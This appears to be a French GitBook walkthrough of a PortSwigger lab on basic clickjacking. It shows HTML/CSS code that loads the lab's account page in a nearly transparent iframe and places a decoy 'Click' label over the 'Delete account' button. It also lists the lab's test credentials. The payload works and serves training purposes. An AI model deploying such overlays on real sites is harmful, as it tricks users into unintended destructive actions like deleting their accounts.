---
icon: arrow-pointer
---

# Clickjacking basique avec protection CSRF

### Basic clickjacking with CSRF token protection

{% embed url="https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected" %}

Ce laboratoire contient une fonctionnalité de connexion ainsi qu’un bouton _Delete account_ protégé par un **jeton CSRF**.\
L’objectif est d’inciter l’utilisateur à cliquer sur un élément affichant le mot « Click » sur un site leurre, de manière à supprimer son compte.

**Identifiants fournis :**

* wiener : peter

Sur la page du compte, on trouve la fonction **Delete account**.

<figure><img src="../../.gitbook/assets/image (359).png" alt=""><figcaption></figcaption></figure>

L’idée est d’utiliser une **balise `<iframe>`** pour intégrer cette page dans notre propre site et tromper l’utilisateur en lui faisant cliquer au bon endroit.

```html
<style>
iframe{
width: 500px;
height: 600px;
}
</style>
<iframe src ="https://0aff004103a38073e5623c7500bd0041.web-security-academy.net/my-account"</iframe>
```

Cette étape permet d’afficher la page cible dans notre propre site.

<figure><img src="../../.gitbook/assets/image (360).png" alt=""><figcaption></figcaption></figure>

On place un texte trompeur (« Click ») exactement au-dessus du bouton _Delete account_ :

```html
<style>
iframe{
width: 500px;
height: 600px;
}
div{
position: relative;
top: 505px;
left: 70px;
}

</style>
<div>Click</div>
<iframe src ="https://0aff004103a38073e5623c7500bd0041.web-security-academy.net/my-account"</iframe>
```

<figure><img src="../../.gitbook/assets/image (361).png" alt=""><figcaption></figcaption></figure>

Pour que la victime ne voie pas l’interface réelle, on réduit la **transparence** de l’iframe :

```html
<style>
iframe{
width: 500px;
height: 600px;
opacity: 0.01;
}
div{
position: relative;
top: 505px;
left: 70px;
}

</style>
<div>Click</div>
<iframe src ="https://0aff004103a38073e5623c7500bd0041.web-security-academy.net/my-account"</iframe>
```

Si le fond de la page ne s’affiche pas, c’est probablement dû à l’absence du paramètre `frameborder="0"` ou à une politique de sécurité du site.\
On peut ajuster l’apparence ainsi :

<figure><img src="../../.gitbook/assets/image (362).png" alt=""><figcaption></figcaption></figure>
